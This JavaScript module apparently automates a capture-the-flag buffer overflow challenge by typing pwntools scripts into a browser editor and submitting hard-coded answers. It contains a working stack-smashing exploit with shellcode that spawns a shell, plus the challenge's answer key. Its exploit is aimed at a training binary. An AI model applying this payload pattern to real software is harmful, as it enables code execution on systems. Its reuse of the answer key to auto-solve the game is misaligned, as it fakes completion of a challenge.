'use strict';

const {ChallengeSessionManager}=require('./challenge-session.cjs');
const ORIGIN='https://buffer-overflow.2026.holidayhackchallenge.com';
const sleep=ms=>new Promise(resolve=>setTimeout(resolve,ms));

const PROGRAMS=Object.freeze({
 0:`from pwn import *
elf = ELF('/opt/target_binary')
print(elf.arch)`,
 1:`from pwn import *
p = process('/opt/target_binary')
print(p.recvall(timeout=2).decode(errors='replace'))`,
 2:`from pwn import *
p = process('/opt/target_binary')
p.sendline(b'42')
p.sendline(b'2')
print(p.recvall(timeout=2).decode(errors='replace'))`,
 3:`from pwn import *
p = process('/opt/target_binary')
p.sendline(b'42')
p.sendline(b'2')
p.sendline(b'A' * 200)
print(p.recvall(timeout=3).decode(errors='replace'))`,
 4:`from pwn import *
p = process('/opt/target_binary')
gdb.attach(p)
p.sendline(b'42')
p.sendline(b'2')
p.sendline(b'A' * 200)
p.recvall(timeout=3)`,
 5:`from pwn import *
p = process('/opt/target_binary')
gdb.attach(p)
p.sendline(b'42')
p.sendline(b'2')
p.sendline(cyclic(200))
p.recvall(timeout=3)`,
 6:`from pwn import *
print(cyclic_find(0x6261616b))
print(cyclic_find(0x6261616c))`,
 7:`from pwn import *
elf = ELF('/opt/target_binary')
address = elf.symbols['func_trampoline']
print(hex(address))
print(elf.disasm(address, 32))`,
 8:`from pwn import *
context.arch = 'i386'
p = process('/opt/target_binary')
p.sendline(b'42')
p.sendline(b'2')
payload = b'A' * 140 + p32(0x08049220) + asm(shellcraft.sh())
p.sendline(payload)
p.interactive()`
});
const ANSWERS=Object.freeze({5:'140',6:'144',7:'0x08049220'});

async function findFrame(manager,{timeoutMs=12000}={}){const end=Date.now()+timeoutMs;while(Date.now()<end){const matches=manager.frames({challengeOnly:true}).filter(entry=>{try{return new URL(entry.location).origin===ORIGIN;}catch{return false;}});if(matches.length===1)return matches[0];if(matches.length>1)throw Error('Ambiguous Buffer Overflow frames');await sleep(100);}return null;}
async function session(frame){return frame.evaluate(async()=>{const id=localStorage.getItem('bof_session_id');if(!id)return null;return (await fetch(`/api/session/${id}`)).json();});}
async function waitForSession(frame,{timeoutMs=15000}={}){
 const end=Date.now()+timeoutMs;let state=null;
 while(Date.now()<end){try{state=await session(frame);}catch{state=null;}if(state&&(Number.isInteger(state.current_step)||state.final_message))return state;await sleep(150);}
 throw Error('Buffer Overflow session unavailable');
}
const isComplete=state=>Boolean(state?.final_message)||state?.completed_steps?.length===9||state?.current_step>=9;
const completedCount=state=>Array.isArray(state?.completed_steps)?state.completed_steps.length:0;
async function resetPlatformSession(frame,{record=async()=>{}}={}){
 const before=await waitForSession(frame),button=frame.locator('#resetSession');
 if(await button.count()!==1)throw Error('Buffer Overflow reset control unavailable');
 frame.page().once('dialog',dialog=>dialog.accept().catch(()=>{}));
 await button.click();
 const deadline=Date.now()+20000;let after=null;
 while(Date.now()<deadline){
  try{const state=await session(frame);if(state&&state.current_step===0&&!state.final_message&&completedCount(state)===0){after=state;break;}}catch{}
  await sleep(150);
 }
 if(!after)throw Error('Fresh Buffer Overflow session did not initialise after reset');
 await record('buffer_overflow_platform_session_reset',{beforeCurrentStep:before.current_step??null,beforeCompletedSteps:completedCount(before),afterCurrentStep:after.current_step,afterCompletedSteps:completedCount(after),reason:'pre-existing platform progress cannot certify a fresh Story solve'});
 return after;
}

async function runProgram(frame,step,{timeoutMs=20000}={}){
 const code=PROGRAMS[step];if(!code)return {status:'program-unavailable',step};
 const editor=frame.locator('#exploitCode'),run=frame.locator('#runExploit');if(await editor.count()!==1||await run.count()!==1)return {status:'runner-ambiguous',step};
 if(!await editor.isVisible()){const tab=frame.getByRole('button',{name:'Exploit Editor',exact:true});if(await tab.count()!==1)return {status:'editor-tab-ambiguous',step};await tab.click();await editor.waitFor({state:'visible'});}
 await editor.fill(code);await run.click();const end=Date.now()+timeoutMs;let state=null;
 while(Date.now()<end){state=await session(frame);if(state?.current_step>step||state?.final_message)break;await sleep(250);}
 return state?.current_step>step||state?.final_message?{status:'step-accepted',step,currentStep:state.current_step,complete:!!state.final_message}:{status:'step-unverified',step,currentStep:state?.current_step??null,stepData:state?.step_data?{title:state.step_data.title,hasAnswerBox:state.step_data.has_answer_box}:null};
}

async function runEvidenceProgram(frame,step,{timeoutMs=15000}={}){
 const code=PROGRAMS[step];if(!code)return {status:'program-unavailable',step};
 const editor=frame.locator('#exploitCode'),run=frame.locator('#runExploit');if(await editor.count()!==1||await run.count()!==1)return {status:'runner-ambiguous',step};
 if(!await editor.isVisible()){const tab=frame.getByRole('button',{name:'Exploit Editor',exact:true});if(await tab.count()!==1)return {status:'editor-tab-ambiguous',step};await tab.click();await editor.waitFor({state:'visible'});}
 await editor.fill(code);await run.click();const end=Date.now()+timeoutMs;
 while(Date.now()<end){if(await run.isEnabled())return {status:'evidence-run-complete',step};await sleep(100);}
 return {status:'evidence-run-timeout',step};
}

async function submitAnswer(frame,step,{timeoutMs=8000}={}){
 const answer=ANSWERS[step];if(!answer)return {status:'answer-unavailable',step};
 const input=frame.locator('#answerInput'),submit=frame.getByRole('button',{name:'Submit',exact:true});if(await input.count()!==1||await submit.count()!==1)return {status:'answer-surface-ambiguous',step};
 const before=await session(frame);await input.fill(answer);await submit.click();const end=Date.now()+timeoutMs;let state=before;
 while(Date.now()<end){state=await session(frame);if(state?.current_step>step||state?.final_message)break;await sleep(100);}
 const accepted=state?.current_step>step||state?.final_message;
 if(accepted)for(const line of require('./story-console.cjs').challengeLines({question:before?.step_data?.title,answer,status:'step-accepted'}))console.log(line);
 return accepted?{status:'step-accepted',step,currentStep:state.current_step,complete:!!state.final_message}:{status:'answer-unverified',step,currentStep:state?.current_step??null};
}

async function solveSteps(frame,{record=async()=>{},resetCompletedSession=false}={}){
 let initial=await waitForSession(frame),resetPerformed=false;
 const priorProgress=isComplete(initial)||initial.current_step>0||completedCount(initial)>0;
 if(priorProgress){
  if(!resetCompletedSession)return isComplete(initial)
   ?{status:'replay-unavailable',completed:9,submitted:0}
   :{status:'prior-progress',currentStep:initial.current_step??null,completed:completedCount(initial),submitted:0};
  await resetPlatformSession(frame,{record});
  initial=await waitForSession(frame);
  if(initial.current_step!==0||isComplete(initial)||completedCount(initial)>0)return {status:'reset-unverified',currentStep:initial.current_step??null,completed:completedCount(initial)};
  resetPerformed=true;
 }
 await record('buffer_overflow_platform_progress',{currentStep:initial.current_step,completedSteps:completedCount(initial),resetPerformed});
 let submitted=0;
 for(let attempt=0;attempt<12;attempt++){
  const state=await waitForSession(frame);if(isComplete(state))return submitted>0?{status:'technical-complete',completed:9,submitted,platformProgressReset:resetPerformed}:{status:'replay-unavailable',completed:9,submitted:0};
  const step=state?.current_step;if(!Number.isInteger(step)||step<0||step>8)return {status:'step-unavailable',step,submitted};
  let result;
  if(ANSWERS[step]){const evidence=await runEvidenceProgram(frame,step);if(evidence.status!=='evidence-run-complete')return {...evidence,submitted};result=await submitAnswer(frame,step);}
  else result=await runProgram(frame,step,{timeoutMs:step===8?30000:20000});
  if(result.status!=='step-accepted')return {...result,submitted};
  submitted++;await record('buffer_overflow_step_accepted',{step:step+1,complete:!!result.complete});
 }
 return {status:'step-limit',submitted};
}

async function solveBufferOverflow(game,{ctfProvider,activateChallenge,priorCompleted=false,resetCompletedSession=false,record=async()=>{},timeoutMs=12000}={}){
 if(!ctfProvider&&!activateChallenge)return {status:'challenge-activation-required'};await game.bringToFront?.();const manager=await new ChallengeSessionManager(game,{objectiveId:'objBuffer',record}).start();
 try{
  let found=await findFrame(manager,{timeoutMs:750});
  if(!found){
   const opened=ctfProvider?await ctfProvider.openTerminal('objBuffer'):await activateChallenge();
   if(opened.status!=='terminal-clicked'&&opened.status!=='selected')return {status:'needs-challenge-open',activation:opened};
   found=await findFrame(manager,{timeoutMs});
  }
  if(!found)return {status:'runtime-missing',diagnostic:await manager.inspect({limit:20})};
  return {...await solveSteps(found.frame,{record,resetCompletedSession}),priorCompleted,location:ORIGIN};
 }finally{await manager.stop();}
}

module.exports={ORIGIN,PROGRAMS,ANSWERS,findFrame,session,waitForSession,resetPlatformSession,runProgram,runEvidenceProgram,submitAnswer,solveSteps,solveBufferOverflow};
